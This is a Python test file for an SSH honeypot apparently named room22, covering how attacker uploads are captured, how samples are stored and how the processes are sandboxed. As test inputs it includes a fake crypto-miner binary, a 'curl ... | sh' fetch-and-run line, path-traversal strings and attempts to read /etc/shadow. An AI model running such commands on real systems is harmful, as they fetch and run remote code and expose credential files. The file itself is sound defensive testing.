"""Files that attackers bring or take, the storage program, and the locks.

The uploads go through the real sftp and scp programs when they are here."""
import asyncio
import glob
import hashlib
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest

from helper import Lab, asyncssh, make_folder

from room22.transfer import ONE_FILE
from room22.vault import Vault, unpack

ELF = b'\x7fELF\x02\x01\x01' + bytes(9) + b'\x02\x00\x3e\x00' + bytes(400) + b'xmrig stratum+tcp://' + os.urandom(3000)
HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def real(lab, tool, *args, script=None):
    """The real OpenSSH programs, with their own files and nothing of the user."""
    env = {**os.environ, 'SSH_ASKPASS_REQUIRE': 'force', 'SSH_ASKPASS': lab.folder + '/ask', 'DISPLAY': 'x'}
    with open(lab.folder + '/ask', 'w') as f:
        f.write('#!/bin/sh\necho 123456\n')
    os.chmod(lab.folder + '/ask', 0o700)
    return asyncio.create_subprocess_exec(tool, '-F', 'none', '-P', str(lab.port), '-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=/dev/null', '-o', 'LogLevel=ERROR', '-o', 'IdentityFile=none', '-o', 'IdentityAgent=none',
                                          *args, env=env, stdin=subprocess.PIPE if script else subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, start_new_session=True)


class Files(unittest.IsolatedAsyncioTestCase):
    async def test_upload_and_what_we_learn(self):
        async with Lab(keep_samples=True) as lab:
            c = await lab.login()
            async with c.start_sftp_client() as sftp:
                async with sftp.open('/tmp/.kw', 'wb') as f:
                    await f.write(ELF)
                await sftp.chmod('/tmp/.kw', 0o755)
                async with sftp.open('/tmp/.kw', 'rb') as f:
                    self.assertEqual(await f.read(), ELF)                                        # they see their own file again
                self.assertIn('.kw', await sftp.listdir('/tmp'))
            sha = hashlib.sha256(ELF).hexdigest()
            self.assertEqual((await c.run('sha256sum /tmp/.kw; md5sum /tmp/.kw; stat -c %s /tmp/.kw')).stdout, '%s  /tmp/.kw\n%s  /tmp/.kw\n%d\n' % (sha, hashlib.md5(ELF).hexdigest(), len(ELF)))
            self.assertIn('ELF 64-bit LSB executable, x86-64', (await c.run('file /tmp/.kw')).stdout)
            await c.run('/tmp/.kw -o stratum+tcp://203.0.113.5:3333', check=False)
            c.close()
            await asyncio.sleep(.2)
            up, = lab.events('upload')
            self.assertEqual((up['path'], up['size'], up['sha256'], up['kind'], up['arch'], up['how'], up['name']), ('/tmp/.kw', len(ELF), sha, 'program', 'x86-64', 'sftp', '.kw'))
            kept, = glob.glob(lab.folder + '/samples/*')
            self.assertEqual(os.path.basename(kept), sha + '.r22')
            self.assertEqual(stat.S_IMODE(os.stat(kept).st_mode), 0o400)                         # nobody can start it
            with open(kept, 'rb') as f:
                raw = f.read()
            self.assertNotIn(b'ELF', raw)
            self.assertNotIn(b'stratum', raw)
            self.assertEqual(unpack(kept), ELF)

    async def test_nothing_is_kept_unless_you_ask(self):
        async with Lab() as lab:
            c = await lab.login()
            async with c.start_sftp_client() as sftp:
                async with sftp.open('/tmp/a', 'wb') as f:
                    await f.write(ELF)
            c.close()
            await asyncio.sleep(.1)
            self.assertEqual(lab.events('upload')[0]['sha256'], hashlib.sha256(ELF).hexdigest())
            self.assertEqual(glob.glob(lab.folder + '/samples/*'), [])

    async def test_every_other_way_in(self):
        """cat, base64, scp and a pipe into a shell are uploads too."""
        async with Lab() as lab:
            c = await lab.login()
            await c.run('cat > /tmp/b; chmod +x /tmp/b', input=ELF, encoding=None)
            self.assertEqual((await c.run('md5sum < /tmp/b')).stdout.split()[0], hashlib.md5(ELF).hexdigest())
            await c.run('sh -s arg', input='#!/bin/sh\nuname -a\ncurl http://203.0.113.9/x.sh | sh\n')
            c.close()
            await asyncio.sleep(.1)
            self.assertIn(hashlib.sha256(ELF).hexdigest(), [e['sha256'] for e in lab.events('upload')])
            self.assertEqual([e['url'] for e in lab.events('url')], ['http://203.0.113.9/x.sh'])

    async def test_too_big_and_too_many(self):
        async with Lab() as lab:
            c = await lab.login()
            with self.assertRaises((asyncssh.SFTPError, asyncssh.Error)):
                async with c.start_sftp_client() as sftp:
                    async with sftp.open('/tmp/big', 'wb') as f:
                        for _ in range(ONE_FILE // 32768 + 40):
                            await f.write(b'\x00' * 32768)
            self.assertLessEqual(lab.events('upload')[0]['size'], ONE_FILE)
            self.assertTrue(lab.events('upload')[0]['cut'])
            async with c.start_sftp_client() as sftp:                                            # many small files
                with self.assertRaises((asyncssh.SFTPError, asyncssh.Error)):
                    for i in range(6000):
                        await sftp.mkdir('/tmp/d%d' % i)
            c.close()
            self.assertEqual(lab.events('bug'), [])

    async def test_strange_paths(self):
        """The paths of the real machine mean nothing here."""
        async with Lab() as lab:
            c = await lab.login()
            async with c.start_sftp_client() as sftp:
                for path in ('../../../../../../etc/hostname', '/proc/self/environ', '/proc/1/root/etc/hostname', '//etc//hostname'):
                    try:
                        async with sftp.open(path) as f:
                            self.assertNotIn(os.uname().nodename, str(await f.read()), path)
                    except asyncssh.SFTPError:
                        pass
                self.assertEqual(await sftp.realpath('/etc/../tmp/./x'), '/tmp/x')
                await sftp.symlink('/', '/tmp/root')
                self.assertEqual(sorted(await sftp.listdir('/tmp/root/home')), sorted(await sftp.listdir('/home')))
                for bad in ('/tmp/' + 'a' * 5000, '/tmp/\x00x', '/tmp/\udcff', ''):
                    try:
                        async with sftp.open(bad, 'w') as f:
                            await f.write('x')
                    except (asyncssh.SFTPError, asyncssh.Error, UnicodeError):
                        pass
            for line in ('scp -t /tmp', 'scp -f /etc/shadow', 'scp -r -t ../../..', 'scp -f /*/*/*', 'scp', 'rsync --server . /'):
                try:
                    await asyncio.wait_for(c.run(line, input=b'C0644 99999999999 ../../x\nC0644 5 a\nhello\x00D0755 0 b\nE\nE\nE\n\x01\xff', encoding=None, check=False), 10)
                except BrokenPipeError:                                                          # we said no before it was all sent
                    pass
            c.close()
            self.assertEqual(lab.events('bug'), [])
            self.assertFalse(os.path.exists('/tmp/root'))

    @unittest.skipUnless(shutil.which('sftp'), 'no OpenSSH here')
    async def test_real_programs(self):
        async with Lab(max_per_ip=50) as lab:
            (await lab.login()).close()
            box = lab.folder + '/box'
            os.mkdir(box)
            for i in range(3):
                with open('%s/f%d' % (box, i), 'wb') as f:
                    f.write(os.urandom(70_000 * i + 11))
            for flag in ([], ['-O']):                                                            # the new way (sftp) and the old way
                p = await real(lab, 'scp', *flag, '-r', '-p', box, 'root@127.0.0.1:/tmp/up' + ''.join(flag))
                self.assertEqual(((await p.communicate())[0], p.returncode), (b'', 0))
                p = await real(lab, 'scp', *flag, '-r', 'root@127.0.0.1:/tmp/up' + ''.join(flag), box + '-back' + ''.join(flag))
                self.assertEqual(((await p.communicate())[0], p.returncode), (b'', 0))
                for i in range(3):
                    with open('%s/f%d' % (box, i), 'rb') as a, open('%s-back%s/f%d' % (box, ''.join(flag), i), 'rb') as b:
                        self.assertEqual(a.read(), b.read())
            p = await real(lab, 'sftp', 'root@127.0.0.1', script=True)
            out = (await p.communicate(b'pwd\ncd /srv/files\nls -l\ndf -h\nget /etc/passwd %s/p\nrename /tmp/up/f0 /tmp/up/g0\nls /tmp/up\nrm /tmp/up/g0\nbye\n' % lab.folder.encode()))[0].decode()
            self.assertEqual(p.returncode, 0, out)
            self.assertIn('/root', out)
            self.assertIn('/tmp/up/g0', out)
            with open(lab.folder + '/p') as f:
                self.assertTrue(f.read().startswith('root:x:0:0'))
            self.assertIn('/etc/passwd', [e['path'] for e in lab.events('file') if e['op'] == 'download'])
            self.assertEqual(lab.events('bug'), [])


class Storage(unittest.TestCase):
    def test_the_storage_trusts_nothing(self):
        """Lines that a stolen front door could send."""
        with tempfile.TemporaryDirectory() as tmp:
            v, now = Vault(tmp + '/v', {'keep_samples': True, 'events_per_day': 20_000}) if os.mkdir(tmp + '/v') is None else None, time.time()
            ok = {'k': 'event', 't': now, 'ev': 'command', 'id': '0123456789', 'ip': '192.0.2.9', 'text': 'id'}
            self.assertTrue(v.take(json.dumps(ok)))
            for bad in (b'\xff\xfe', '[]', '{}', '1', 'null', '{"k":"event"}', '[' * 90_000, json.dumps({**ok, 'id': '../../../x'}), json.dumps({**ok, 'ev': '../x'}), json.dumps({'k': 'flush'}), json.dumps({'k': '__init__', 'folder': '/'}),
                        json.dumps({'k': 'cast', 'id': '../../etc/x', 'head': {}, 'frames': []}), json.dumps({'k': 'cast', 'id': '0123456789', 'head': {}, 'frames': 'x'}), json.dumps({'k': 'sample', 'id': '0123456789', 'up': '0123456789', 'data': '***'})):
                self.assertFalse(v.take(bad), bad[:60])
            v.take(json.dumps({**ok, 't': 5}))                                                   # a false time
            v.take(json.dumps({'k': 'sample', 'id': '0123456789', 'up': 'aaaaaaaaaa', 'data': 'QUJD', 'end': True, 'whole': True}))
            for i in range(400):
                v.take(json.dumps({**ok, 'text': 'x' * 200}))
            v.flush()
            files = sorted(os.path.relpath(os.path.join(d, f), tmp + '/v') for d, _, fs in os.walk(tmp + '/v') for f in fs)
            day = time.strftime('%F', time.gmtime())
            self.assertEqual(files, ['events-%s.jsonl' % day, 'samples/%s.r22' % hashlib.sha256(b'ABC').hexdigest()])
            self.assertEqual(os.listdir(tmp), ['v'])
            with open(tmp + '/v/' + files[0]) as f:
                lines = [json.loads(x) for x in f]
            self.assertTrue(all(abs(e['t'] - now) < 60 for e in lines))
            self.assertLess(os.path.getsize(tmp + '/v/' + files[0]), 25_000)                     # the daily limit


class Lock(unittest.TestCase):
    def test_both_programs_lock_themselves_in(self):
        """Starts the door and the storage as two programs, like systemd does,
        and tries to get out of each of them after the lock is on."""
        with tempfile.TemporaryDirectory() as tmp:
            os.mkdir(tmp + '/data')
            make_folder(tmp + '/data')
            code = '''
import os, socket, subprocess, sys
sys.path.insert(0, %r)
from room22.lock import lock
folder = sys.argv[1] if len(sys.argv) > 1 else None
v = lock(folder)
if not v:
    print('no lock'); sys.exit()
def tcp():
    s = socket.socket(); s.settimeout(2); s.connect(('127.0.0.1', int(os.environ['PORT'])))
def listen():
    s = socket.socket(); s.bind(('127.0.0.1', 0)); s.listen()
for name, f in dict(read=lambda: open('/etc/passwd').read(), folder=lambda: os.listdir('/home'), write=lambda: open('/tmp/room22-out', 'w'), start=lambda: subprocess.run(['/bin/true']), keys=lambda: open(os.environ['DATA'] + '/keys/rsa').read(),
                    connect=tcp, listen=listen, signal=lambda: os.kill(os.getppid(), 0), own=lambda: open(os.environ['DATA'] + '/note', 'w').write('x')).items():
    try:
        f(); print(name, 'OPEN')
    except PermissionError:
        print(name, 'closed')
print(v)
''' % HERE
            import socket
            with socket.socket() as s:
                s.bind(('127.0.0.1', 0))
                s.listen()
                env = {**os.environ, 'DATA': tmp + '/data', 'PORT': str(s.getsockname()[1])}
                for args, free in (([], set()), ([tmp + '/data'], {'keys', 'own'})):             # the storage may use its own folder, nothing else
                    out = subprocess.run([sys.executable, '-B', '-c', code, *args], env=env, capture_output=True, text=True, timeout=30)
                    if 'no lock' in out.stdout:
                        self.skipTest('this kernel has no Landlock')
                    lines, version = dict(l.split() for l in out.stdout.splitlines()[:-1]), int(out.stdout.split()[-1])
                    may = free | ({'signal'} if version < 6 else set()) | ({'connect', 'listen'} if version < 4 else set())
                    self.assertEqual(len(lines), 9, out.stderr)
                    self.assertEqual({k for k, v in lines.items() if v == 'OPEN'}, may)


if __name__ == '__main__':
    unittest.main()
